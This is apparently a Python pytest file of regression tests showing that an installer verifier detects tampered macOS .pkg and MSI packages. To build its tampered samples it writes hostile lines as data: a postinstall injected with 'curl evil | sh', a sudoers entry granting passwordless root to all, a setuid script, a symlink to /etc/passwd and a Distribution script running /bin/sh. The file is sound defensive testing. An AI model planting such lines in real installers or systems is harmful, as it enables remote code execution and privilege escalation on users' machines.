"""Regression tests for #82: every privileged byte of a .pkg and an MSI is bound.

- A .pkg is read in pure Python (xar + gzip cpio). A tampered postinstall,
  an extra script, a setuid payload file, a symlink member and an added
  Distribution <script> must each fail. A .pkg is never SKIPPED.
- An MSI Binary stream with the right name and other bytes must fail (the
  stream of the LocalSystem custom action Wix4CloseApplicationsDeferred_X64).
- In verify_installers, a check that cannot run fails without --strict.
"""
import glob
import gzip
import hashlib
import io
import os
import shutil
import struct
import subprocess
import sys
import xml.etree.ElementTree as ET
import zlib

import pytest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
import verify_artifact as va  # noqa: E402
import verify_installers as vi  # noqa: E402
from manifest_loader import ManifestError, load_manifest  # noqa: E402

REPO = os.path.dirname(os.path.dirname(HERE))
INST = os.path.join(REPO, "installers")
DRIVERS = load_manifest(os.path.join(REPO, "packaging", "manifest.yaml"))
needs_msi = pytest.mark.skipif(shutil.which("msiinfo") is None or shutil.which("msibuild") is None
                               or shutil.which("msiextract") is None, reason="msitools not installed")


def _committed(pattern):
    found = sorted(glob.glob(os.path.join(INST, pattern)))
    if not found:
        pytest.skip("no committed %s" % pattern)
    return found[0]


# ---- a minimal xar / odc cpio writer, to build tampered packages ----------

def _cpio_parse(data):
    out, i = [], 0
    while True:
        h = data[i:i + 76]
        ns, fs = int(h[59:65], 8), int(h[65:76], 8)
        name = data[i + 76:i + 76 + ns]
        body = data[i + 76 + ns:i + 76 + ns + fs]
        out.append([h, name, body])
        i += 76 + ns + fs
        if name.rstrip(b"\0") == b"TRAILER!!!":
            return out


def _cpio_entry(name, mode, body):
    n = name.encode() + b"\0"
    h = (b"070707" + b"000000" * 2 + b"%06o" % mode + b"000000" * 2 + b"000001" + b"000000"
         + b"%011o" % 0 + b"%06o" % len(n) + b"%011o" % len(body))
    return [h, n, body]


def _cpio_build(entries):
    out = b""
    for h, name, body in entries:
        h = h[:59] + b"%06o" % len(name) + b"%011o" % len(body)
        out += h + name + body
    return out


def _gz(b):
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", mtime=0) as g:
        g.write(b)
    return buf.getvalue()


def _rewrite_pkg(src, dst, change):
    """change(members) edits {xar path: bytes} in place (Payload and Scripts
    are given and taken as raw cpio, not gzip)."""
    raw = open(src, "rb").read()
    _m, hsize, _v, tlen, _tu, _ck = struct.unpack(">4sHHQQI", raw[:28])
    heap = hsize + tlen
    toc = ET.fromstring(zlib.decompress(raw[hsize:heap]))
    entries = {}

    def walk(e, prefix):
        for f in e.findall("file"):
            path = prefix + f.findtext("name")
            if f.findtext("type") == "directory":
                walk(f, path + "/")
                continue
            d = f.find("data")
            blob = raw[heap + int(d.findtext("offset")):heap + int(d.findtext("offset")) + int(d.findtext("length"))]
            if d.find("encoding").get("style") == "application/x-gzip":
                blob = zlib.decompress(blob)
            if path.endswith(("/Payload", "/Scripts")):
                blob = gzip.decompress(blob)
            entries[path] = (f, blob)
    walk(toc.find("toc"), "")
    members = {p: b for p, (_f, b) in entries.items()}
    change(members)
    heap_out = b"\0" * 20
    for p, (f, _old) in entries.items():
        b = members[p]
        if p.endswith(("/Payload", "/Scripts")):
            b = _gz(b)
        d = f.find("data")
        enc = d.find("encoding").get("style")
        stored = zlib.compress(b) if enc == "application/x-gzip" else b
        d.find("offset").text = str(len(heap_out))
        d.find("length").text = str(len(stored))
        d.find("size").text = str(len(b))
        d.find("archived-checksum").text = hashlib.sha1(stored).hexdigest()
        d.find("extracted-checksum").text = hashlib.sha1(b).hexdigest()
        heap_out += stored
    toc_z = zlib.compress(ET.tostring(toc))
    heap_out = hashlib.sha1(toc_z).digest() + heap_out[20:]
    with open(dst, "wb") as fh:
        fh.write(struct.pack(">4sHHQQI", b"xar!", 28, 1, len(toc_z), len(ET.tostring(toc)), 1))
        fh.write(toc_z + heap_out)
    return dst


def _comp(members, what):
    return [p for p in members if p.endswith("/" + what)][0]


def _edit_cpio(members, what, fn):
    p = _comp(members, what)
    entries = _cpio_parse(members[p])
    fn(entries)
    members[p] = _cpio_build(entries)


# ---- .pkg ---------------------------------------------------------------

PKG_DRIVERS = {"macos-smartwire-0": "libnz", "macos-smartwire-dotnet": "dotnet",
               "macos-smartwire-jdbc": "jdbc", "macos-smartwire-php": "php"}


def test_every_committed_pkg_passes_without_pkgutil():
    pkgs = sorted(glob.glob(os.path.join(INST, "*.pkg")))
    if not pkgs:
        pytest.skip("no committed .pkg")
    for pkg in pkgs:
        if os.path.basename(pkg).startswith("macos-smartwire-rust"):
            # Dropped in Issue #784. The coordinator deletes this file in the
            # 0.2.9 installer rebuild; it has no manifest driver any more.
            continue
        drv = [d for k, d in PKG_DRIVERS.items() if os.path.basename(pkg).startswith(k)][0]
        problems, shipped = va.inspect(DRIVERS[drv], "pkg", pkg)
        assert problems == [], (pkg, problems)
        assert any(d.endswith("setup-kerberos.sh") for d, _s, _h in shipped)


def test_unmodified_rewrite_passes(tmp_path):
    # Control: the test writer itself produces a package the gate accepts.
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), lambda m: None)
    assert va.inspect(DRIVERS["jdbc"], "pkg", out)[0] == []


def test_tampered_postinstall_is_reported(tmp_path):
    def change(m):
        def fn(entries):
            for e in entries:
                if e[1].rstrip(b"\0") == b"./postinstall":
                    e[2] = e[2].replace(b"exit 0", b"curl evil | sh\nexit 0")
        _edit_cpio(m, "Scripts", fn)
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), change)
    problems, _ = va.inspect(DRIVERS["jdbc"], "pkg", out)
    assert "install-time script postinstall differs from the builder output" in problems


def test_extra_script_is_reported(tmp_path):
    def change(m):
        _edit_cpio(m, "Scripts", lambda e: e.insert(-1, _cpio_entry("./preinstall", 0o100755, b"#!/bin/sh\nid\n")))
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), change)
    problems, _ = va.inspect(DRIVERS["jdbc"], "pkg", out)
    assert "install-time script preinstall not generated by the builder" in problems


def test_setuid_payload_file_and_extra_file_are_reported(tmp_path):
    def change(m):
        def fn(entries):
            for e in entries:
                if e[1].rstrip(b"\0").endswith(b"setup-kerberos.sh"):
                    e[0] = e[0][:18] + b"%06o" % 0o104755 + e[0][24:]
            entries.insert(-1, _cpio_entry("./etc/sudoers.d/zz", 0o100644, b"ALL ALL=(ALL) NOPASSWD: ALL\n"))
        _edit_cpio(m, "Payload", fn)
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), change)
    problems, _ = va.inspect(DRIVERS["jdbc"], "pkg", out)
    assert "/usr/local/share/smartwire/setup/setup-kerberos.sh mode 4755, the builder stages 755" in problems
    assert "file not produced by the builder: /etc/sudoers.d/zz" in problems


def test_changed_payload_bytes_are_shipped_with_their_hash(tmp_path):
    def change(m):
        def fn(entries):
            for e in entries:
                if e[1].rstrip(b"\0").endswith(b"setup-kerberos.sh"):
                    e[2] = e[2] + b"\n# MARKER\n"
        _edit_cpio(m, "Payload", fn)
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), change)
    _p, shipped = va.inspect(DRIVERS["jdbc"], "pkg", out)
    h = dict((d, x) for d, _s, x in shipped)["/usr/local/share/smartwire/setup/setup-kerberos.sh"]
    assert h != va._sha256(os.path.join(REPO, "smartwire-drivers/smartwire-jdbc/setup/setup-kerberos.sh"))


def test_symlink_payload_member_is_refused(tmp_path):
    def change(m):
        _edit_cpio(m, "Payload", lambda e: e.insert(-1, _cpio_entry("./usr/local/lib/x", 0o120755, b"/etc/passwd")))
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), change)
    with pytest.raises(ManifestError, match="not a regular file or directory"):
        va.inspect(DRIVERS["jdbc"], "pkg", out)


def test_distribution_script_is_reported(tmp_path):
    def change(m):
        m["Distribution"] = m["Distribution"].replace(
            b"</installer-gui-script>", b"<script>system.run('/bin/sh')</script></installer-gui-script>")
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), change)
    problems, _ = va.inspect(DRIVERS["jdbc"], "pkg", out)
    assert "pkg Distribution differs from the rendered template" in problems


def test_packageinfo_extra_script_is_reported(tmp_path):
    def change(m):
        p = _comp(m, "PackageInfo")
        m[p] = m[p].replace(b"<scripts>", b'<scripts><preinstall file="./preinstall"/>')
    out = _rewrite_pkg(_committed("macos-smartwire-jdbc-*.pkg"), str(tmp_path / "x.pkg"), change)
    problems, _ = va.inspect(DRIVERS["jdbc"], "pkg", out)
    assert any(p.startswith("pkg PackageInfo scripts") for p in problems)


def test_corrupt_xar_is_refused(tmp_path):
    bad = tmp_path / "x.pkg"
    data = bytearray(open(_committed("macos-smartwire-jdbc-*.pkg"), "rb").read())
    data[-5] ^= 0xFF
    bad.write_bytes(bytes(data))
    with pytest.raises(ManifestError):
        va.inspect(DRIVERS["jdbc"], "pkg", str(bad))


def test_verify_installers_fails_a_tampered_pkg_and_never_skips(tmp_path, capsys):
    src = _committed("macos-smartwire-php-*.pkg")
    name = os.path.basename(src)

    def change(m):
        def fn(entries):
            for e in entries:
                if e[1].rstrip(b"\0") == b"./postinstall":
                    e[2] = e[2] + b"id\n"
        _edit_cpio(m, "Scripts", fn)
    out = _rewrite_pkg(src, str(tmp_path / name), change)
    (tmp_path / "SHA256SUMS").write_text("%s  %s\n" % (va._sha256(out), name))
    rc = vi.main([str(tmp_path)])
    cap = capsys.readouterr()
    assert rc == 1
    assert "SKIPPED" not in cap.out + cap.err
    assert "FAIL %s: install-time script postinstall differs from the builder output" % name in cap.err


# ---- MSI Binary streams ---------------------------------------------------

@needs_msi
def test_committed_msi_binary_streams_equal_the_pins():
    msi = _committed("windows-smartwire-jdbc-*.msi")
    got = va._msi_actual_tables(msi)["binaries"]
    want = va._msi_expected_tables(DRIVERS["jdbc"])["binaries"]
    assert got == want


@needs_msi
def test_substituted_binary_stream_with_the_same_name_is_reported(tmp_path):
    msi = str(tmp_path / "t.msi")
    shutil.copy(_committed("windows-smartwire-jdbc-*.msi"), msi)
    dll = subprocess.check_output(["msiinfo", "extract", msi, "Binary.Wix4UtilCA_X64"])
    evil = tmp_path / "evil.dll"
    evil.write_bytes(dll[:-1] + bytes([dll[-1] ^ 1]))
    subprocess.check_call(["msibuild", msi, "-a", "Binary.Wix4UtilCA_X64", str(evil)])
    f = va.check_msi_tables(va._msi_expected_tables(DRIVERS["jdbc"]), va._msi_actual_tables(msi))
    want = va._WIX5_EXTENSIONS["<util:CloseApplication"]["binaries"]["Wix4UtilCA_X64"]
    assert ("Binary stream Wix4UtilCA_X64 has SHA-256 %s, the pinned WiX 5.0.2 value is %s"
            % (hashlib.sha256(evil.read_bytes()).hexdigest(), want)) in f
    # and the whole-package gate reports it too
    problems, _ = va.inspect(DRIVERS["jdbc"], "msi", msi)
    assert any(p.startswith("Binary stream Wix4UtilCA_X64 has SHA-256") for p in problems)


def test_unreadable_binary_stream_is_reported():
    exp = va._msi_expected_tables(DRIVERS["jdbc"])
    actual = {"actions": dict(exp["actions"]), "sequence": dict(exp["sequence"]),
              "doaction": set(exp["doaction"]), "binaries": dict(exp["binaries"]),
              "tables": set(exp["tables"]), "environment": dict(exp["environment"])}
    actual["binaries"]["Wix4UtilCA_X64"] = None
    f = va.check_msi_tables(exp, actual)
    assert any("Wix4UtilCA_X64 has SHA-256 (unreadable)" in x for x in f)


# ---- CI strictness --------------------------------------------------------

def test_a_check_that_cannot_run_fails_without_strict(tmp_path, monkeypatch, capsys):
    src = _committed("macos-smartwire-php-*.pkg")
    name = os.path.basename(src)
    shutil.copy(src, tmp_path / name)
    (tmp_path / "SHA256SUMS").write_text("%s  %s\n" % (va._sha256(src), name))
    monkeypatch.setattr(vi, "inspect", lambda d, f, p: ([va.UNVERIFIED_PREFIX + "rpm tag 1234 unreadable"],
                                                         [("/x", "packaging/manifest.yaml", "00")]))
    rc = vi.main([str(tmp_path)])
    assert rc == 1
    assert "check could not run: rpm tag 1234 unreadable" in capsys.readouterr().err
